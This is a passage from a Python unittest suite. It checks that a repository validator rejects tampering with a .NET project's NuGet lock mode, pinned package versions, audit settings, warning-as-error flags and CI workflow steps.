            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet format CodingAgent.slnx --verify-no-changes --no-restore",
                "dotnet format CodingAgent.slnx --verify-no-changes --no-restore "
                "/P:WarningsNotAsErrors=CS0618",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_publish_command_warning_suppression_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet publish tools/CodingAgent.EventArchiveRestore/CodingAgent.EventArchiveRestore.csproj \\",
                "dotnet publish tools/CodingAgent.EventArchiveRestore/CodingAgent.EventArchiveRestore.csproj "
                "/p:NoWarn=CS0618 \\",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_test_command_warn_as_message_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet test CodingAgent.slnx --configuration Release --no-build --no-restore --nologo",
                "dotnet test CodingAgent.slnx --configuration Release --no-build --no-restore --nologo "
                "--warnasmessage=MSB3277",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_build_command_warn_not_as_error_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "-warnnotaserror:CS0618",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_dotnet_msbuild_warning_downgrade_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "      - name: Build release with warnings as errors\n",
                "      - name: MSBuild warning downgrade bypass\n"
                "        run: dotnet msbuild CodingAgent.slnx /p:MSBuildWarningsAsMessages=MSB3277\n\n"
                "      - name: Build release with warnings as errors\n",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_long_property_msbuild_warning_exception_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "--property:MSBuildWarningsNotAsErrors=MSB3277",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_double_dash_warn_not_as_error_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "--warnnotaserror=CS0618",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_single_dash_warn_as_message_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "-warnasmessage:MSB3277",
            ),
            "forbidden command-line warning policy override",
        )

    def test_rejects_command_line_nowarn_switch(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "/NoWarn:CS0618",
            ),
            "forbidden command-line warning policy override",
        )

    def test_requires_repository_restore_locked_mode_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<RestoreLockedMode>true</RestoreLockedMode>",
                "<RestoreLockedMode>false</RestoreLockedMode>",
            ),
            "RestoreLockedMode=true exactly once",
        )

    def test_rejects_duplicate_repository_restore_locked_mode_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "    <RestoreLockedMode>true</RestoreLockedMode>\n",
                "    <RestoreLockedMode>true</RestoreLockedMode>\n"
                "    <RestoreLockedMode>true</RestoreLockedMode>\n",
            ),
            "RestoreLockedMode=true exactly once",
        )

    def test_rejects_conditional_repository_restore_locked_mode_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<RestoreLockedMode>true</RestoreLockedMode>",
                '<RestoreLockedMode Condition="\'$(CI)\' == \'true\'">true</RestoreLockedMode>',
            ),
            "RestoreLockedMode=true exactly once",
        )

    def test_rejects_case_drifted_repository_restore_locked_mode_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<RestoreLockedMode>true</RestoreLockedMode>",
                "<RestoreLOCKEDMode>true</RestoreLOCKEDMode>",
            ),
            "RestoreLockedMode=true exactly once",
        )

    def test_rejects_project_level_restore_locked_mode_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <RestoreLockedMode>false</RestoreLockedMode>",
            ),
            "must not override repository lock authority through RestoreLockedMode",
        )

    def test_rejects_project_level_restore_lock_file_generation_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                "    <TargetFramework>net10.0</TargetFramework>",
                "    <TargetFramework>net10.0</TargetFramework>\n"
                "    <RestorePackagesWithLockFile>false</RestorePackagesWithLockFile>",
            ),
            "must not override repository lock authority through RestorePackagesWithLockFile",
        )

    def test_rejects_implicit_command_restore_locked_mode_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                ".github/workflows/production-ci.yml",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror",
                "dotnet build CodingAgent.slnx --configuration Release --no-restore --nologo -warnaserror "
                "--property:RestoreLockedMode=false",
            ),
            "forbidden command-line lock policy override",
        )

    def test_rejects_explicit_command_restore_lock_file_generation_override(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode",
                "dotnet restore CodingAgent.slnx --nologo --configfile NuGet.Config --locked-mode "
                "/p:RestorePackagesWithLockFile=false",
            ),
            "forbidden command-line lock policy override",
        )

    def test_rejects_floating_direct_package_version(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                'Include="Microsoft.Data.SqlClient" Version="7.0.2"',
                'Include="Microsoft.Data.SqlClient" Version="7.*"',
            ),
            "stable numeric literal",
        )

    def test_rejects_ranged_direct_package_version(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                'Include="Microsoft.Data.SqlClient" Version="7.0.2"',
                'Include="Microsoft.Data.SqlClient" Version="[7.0.2,8.0.0)"',
            ),
            "stable numeric literal",
        )

    def test_rejects_msbuild_expression_direct_package_version(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                'Include="Microsoft.Data.SqlClient" Version="7.0.2"',
                'Include="Microsoft.Data.SqlClient" Version="$(SqlClientVersion)"',
            ),
            "stable numeric literal",
        )

    def test_rejects_conditional_direct_package_reference(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                'Include="Microsoft.Data.SqlClient" Version="7.0.2"',
                'Include="Microsoft.Data.SqlClient" Version="7.0.2" Condition="\'$(UseSql)\' == \'true\'"',
            ),
            "must be unconditional",
        )

    def test_rejects_package_reference_update_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                'Include="Microsoft.Data.SqlClient" Version="7.0.2"',
                'Update="Microsoft.Data.SqlClient" Version="7.0.2"',
            ),
            "forbidden attributes",
        )

    def test_rejects_child_package_version_metadata(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                '<PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />',
                '<PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2">\n'
                '      <Version>7.0.2</Version>\n'
                '    </PackageReference>',
            ),
            "must not declare child version metadata",
        )

    def test_rejects_duplicate_case_drifted_package_id(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                '<PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />',
                '<PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />\n'
                '    <PackageReference Include="microsoft.data.sqlclient" Version="7.0.2" />',
            ),
            "duplicate PackageReference package ID",
        )

    def test_rejects_hidden_package_version_authority(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                '<PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />',
                '<PackageVersion Include="Microsoft.Data.SqlClient" Version="7.0.2" />\n'
                '    <PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />',
            ),
            "competing NuGet package authority through PackageVersion",
        )

    def test_rejects_unreviewed_central_package_management_file(self) -> None:
        def mutate(root: Path) -> None:
            (root / "Directory.Packages.props").write_text(
                "<Project><PropertyGroup><ManagePackageVersionsCentrally>true"
                "</ManagePackageVersionsCentrally></PropertyGroup></Project>\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "Directory.Packages.props is forbidden")

    def test_rejects_lock_direct_type_drift(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/packages.lock.json",
                '"Microsoft.Data.SqlClient": {\n        "type": "Direct"',
                '"Microsoft.Data.SqlClient": {\n        "type": "Transitive"',
            ),
            "direct package declarations do not match",
        )

    def test_rejects_lock_requested_range_drift(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/packages.lock.json",
                '"requested": "[7.0.2, )"',
                '"requested": "[7.0.1, )"',
            ),
            "requested range must be",
        )

    def test_rejects_lock_resolved_version_drift(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/packages.lock.json",
                '"requested": "[7.0.2, )",\n        "resolved": "7.0.2"',
                '"requested": "[7.0.2, )",\n        "resolved": "7.0.1"',
            ),
            "resolved version must equal declared literal",
        )

    def test_rejects_extra_direct_package_in_lock(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/packages.lock.json",
                '"Azure.AI.OpenAI": {\n        "type": "Transitive"',
                '"Azure.AI.OpenAI": {\n        "type": "Direct"',
            ),
            "direct package declarations do not match",
        )

    def test_rejects_missing_direct_package_declaration(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "src/CodingAgent.Api/CodingAgent.Api.csproj",
                '    <PackageReference Include="Microsoft.Data.SqlClient" Version="7.0.2" />\n',
                "",
            ),
            "direct package declarations do not match",
        )

    def test_rejects_malformed_lock_framework_shape(self) -> None:
        def mutate(root: Path) -> None:
            path = root / "src/CodingAgent.Api/packages.lock.json"
            document = json.loads(path.read_text(encoding="utf-8"))
            document["dependencies"]["net10.0"] = []
            path.write_text(
                json.dumps(document, indent=2) + "\n",
                encoding="utf-8",
                newline="\n",
            )

        self.validate_mutation(mutate, "malformed framework dependency data")

    def test_requires_fail_closed_audit_properties(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "<NuGetAudit>true</NuGetAudit>",
                "<NuGetAudit>false</NuGetAudit>",
            ),
            "NuGetAudit=true",
        )

    def test_requires_all_nuget_audit_warning_codes_as_errors(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                ";NU1900;NU1901",
                ";NU1901",
            ),
            "NU1900-NU1905",
        )

    def test_rejects_nuget_audit_warning_suppression(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Directory.Build.props",
                "</PropertyGroup>",
                "  <NoWarn>$(NoWarn);NU1903</NoWarn>\n  </PropertyGroup>",
            ),
            "must not suppress NuGet audit warnings",
        )

    def test_rejects_docker_restore_without_repository_config(self) -> None:
        self.validate_mutation(
            lambda root: self.replace_once(
                root,
                "Dockerfile.csi-probe",
                "COPY global.json Directory.Build.props NuGet.Config ./",
                "COPY global.json Directory.Build.props ./",
            ),
            "COPY NuGet.Config",
        )

    def test_rejects_ci_validator_after_restore(self) -> None:
        def mutate(root: Path) -> None:
            line = f"      - name: Validate NuGet restore invocation boundary\n        run: {boundary.VALIDATOR_COMMAND}\n"
            self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                line,
                "",
            )
            self.replace_in_job_once(
                root,
                ".github/workflows/production-ci.yml",
                "test-build-scan",
                "      - name: Audit NuGet vulnerabilities\n",
                line + "\n      - name: Audit NuGet vulnerabilities\n",
            )

        self.validate_mutation(mutate, "fresh NuGet cache preflight")


if __name__ == "__main__":
    unittest.main()
